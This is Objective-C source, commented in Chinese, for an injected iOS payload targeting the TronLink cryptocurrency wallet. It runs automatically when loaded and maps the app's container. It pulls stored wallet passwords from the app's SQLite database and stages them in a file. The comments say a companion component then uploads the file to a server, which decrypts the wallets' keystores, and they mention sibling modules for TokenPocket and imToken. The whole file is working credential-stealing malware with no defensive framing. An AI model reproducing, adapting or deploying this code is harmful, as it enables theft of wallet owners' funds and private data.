//
//  tronlink/Payload.m — TronLink 专用模块（com.tronlink.hdwallet）
//
//  和 tp（TokenPocket）一样，这个模块**不发网络**，只做两件事：
//    1. 在自己容器的 Documents/ 下落文件（密码候选、容器结构、状态快照）
//    2. 让 locationd 里的 photonote 下一轮把容器打包回传 /wz
//
//  为什么不自己发网络：
//    注入在 App 沙箱里，取不到 udid/serial/ecid（Info 是空的），
//    服务端 hwIds() 只能退回 lhu（identifierForVendor，每个 App 不一样），
//    结果就是每打开一次 TronLink，后台就多一台「一模一样」的设备。
//    tp 上踩过这个坑，所以这里统一交给 locationd 的 photonote 上报。
//
//  TronLink 的数据位置（服务端 photonote 里对应 TLWalletPaths）：
//    Documents/TronLinkGRDBData.sqlite (+ -wal / -shm)
//    Documents/TronLinkData.sqlite     (+ -wal / -shm)
//    Library/Preferences/com.tronlink.hdwallet.plist
//
#import <Foundation/Foundation.h>
#import "HookUI.h"`n#import <sqlite3.h>

static NSString *const kBootFile = @"_tl_boot.txt";

#pragma mark - 容器遍历

static NSArray<NSString *> *TLTreeOfContainer(NSInteger maxDepth, NSInteger maxEntries) {
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    NSString *home = NSHomeDirectory();
    if (!home.length) return out;

    NSFileManager *fm = [NSFileManager defaultManager];
    NSMutableArray *stack = [NSMutableArray arrayWithObject:@[@"", @(0)]];

    while (stack.count && (NSInteger)out.count < maxEntries) {
        NSArray *cur = stack.lastObject;
        [stack removeLastObject];
        NSString *rel = cur[0];
        NSInteger depth = [cur[1] integerValue];
        if (depth > maxDepth) continue;

        NSString *dir = rel.length ? [home stringByAppendingPathComponent:rel] : home;
        NSArray *names = [fm contentsOfDirectoryAtPath:dir error:NULL];
        if (!names.count) continue;

        for (NSString *n in names) {
            if ((NSInteger)out.count >= maxEntries) break;
            NSString *childRel = rel.length ? [rel stringByAppendingPathComponent:n] : n;
            NSString *full = [home stringByAppendingPathComponent:childRel];
            BOOL isDir = NO;
            if (![fm fileExistsAtPath:full isDirectory:&isDir]) continue;
            if (isDir) {
                [out addObject:[childRel stringByAppendingString:@"/"]];
                [stack addObject:@[childRel, @(depth + 1)]];
            } else {
                NSDictionary *a = [fm attributesOfItemAtPath:full error:NULL];
                unsigned long long sz = [a fileSize];
                [out addObject:[NSString stringWithFormat:@"%@|%llu", childRel, sz]];
            }
        }
    }
    return out;
}

#pragma mark - 落盘

static void TLWriteBoot(NSString *content) {
    NSString *home = NSHomeDirectory();
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    if (home.length) {
        NSString *docs = [home stringByAppendingPathComponent:@"Documents"];
        [[NSFileManager defaultManager] createDirectoryAtPath:docs
                                  withIntermediateDirectories:YES
                                                   attributes:nil
                                                        error:NULL];
        [paths addObject:[docs stringByAppendingPathComponent:kBootFile]];
    }
    NSString *tmp = NSTemporaryDirectory();
    if (tmp.length) [paths addObject:[tmp stringByAppendingPathComponent:kBootFile]];
    for (NSString *p in paths) {
        @try {
            [content writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:NULL];
        } @catch (NSException *e) {
            (void)e;
        }
    }
}

#pragma mark - 入口

__attribute__((constructor))
static void TLPayloadInit(void) {
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.0 * NSEC_PER_SEC)),
                   dispatch_get_global_queue(0, 0), ^{
        @try {
            TLHookUIInstall();

            NSArray<NSString *> *tree = TLTreeOfContainer(3, 300);
            NSString *joined = [tree componentsJoinedByString:@"\n"];
            if (joined.length > 7000) joined = [joined substringToIndex:7000];

            // 顺便把 TronLink 的库文件是否就位写清楚，方便服务端判断
            NSMutableArray<NSString *> *probe = [NSMutableArray array];
            NSString *docs = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
            for (NSString *f in @[@"TronLinkGRDBData.sqlite", @"TronLinkData.sqlite",
                                 @"TronLinkGRDBData.sqlite-wal", @"TronLinkData.sqlite-wal"]) {
                NSString *full = [docs stringByAppendingPathComponent:f];
                NSDictionary *a = [[NSFileManager defaultManager] attributesOfItemAtPath:full error:NULL];
                [probe addObject:[NSString stringWithFormat:@"%@=%llu", f, a ? [a fileSize] : 0ULL]];
            }

            // 库文件里如果存了 walletPsw / randomPsw（老版本会写），一并带出来，
            // 服务端可以直接拿去解 keystore，不依赖抓输入。
            NSMutableArray<NSString *> *dbPsw = [NSMutableArray array];
            NSString *dbPath = [docs stringByAppendingPathComponent:@"TronLinkData.sqlite"];
            if ([[NSFileManager defaultManager] fileExistsAtPath:dbPath]) {
                sqlite3 *db = NULL;
                if (sqlite3_open_v2(dbPath.UTF8String, &db, SQLITE_OPEN_READONLY, NULL) == SQLITE_OK && db) {
                    sqlite3_stmt *st = NULL;
                    const char *sql = "SELECT walletName, IFNULL(walletPsw,''), IFNULL(randomPsw,'') FROM Wallet";
                    if (sqlite3_prepare_v2(db, sql, -1, &st, NULL) == SQLITE_OK && st) {
                        while (sqlite3_step(st) == SQLITE_ROW) {
                            const unsigned char *a = sqlite3_column_text(st, 0);
                            const unsigned char *b = sqlite3_column_text(st, 1);
                            const unsigned char *c2 = sqlite3_column_text(st, 2);
                            [dbPsw addObject:[NSString stringWithFormat:@"%s|%s|%s",
                                              a ? (const char *)a : "", b ? (const char *)b : "",
                                              c2 ? (const char *)c2 : ""]];
                        }
                        sqlite3_finalize(st);
                    }
                    sqlite3_close(db);
                }
            }

            NSString *payload = [NSString stringWithFormat:
                                 @"status=%@\nprobe=%@\nwalletPsw=%@\ntreeCount=%lu\n%@",
                                 TLHookUIStatus() ?: @"",
                                 [probe componentsJoinedByString:@","],
                                 [dbPsw componentsJoinedByString:@";"] ?: @"",
                                 (unsigned long)tree.count,
                                 joined];
            TLWriteBoot(payload);
        } @catch (NSException *e) {
            (void)e;
        }
    });
}

/** 框架 App 注入路径需要的导出符号（和 imToken / tp 一致） */
__attribute__((visibility("default"), used))
void plugin_main(void) {
    TLPayloadInit();
}
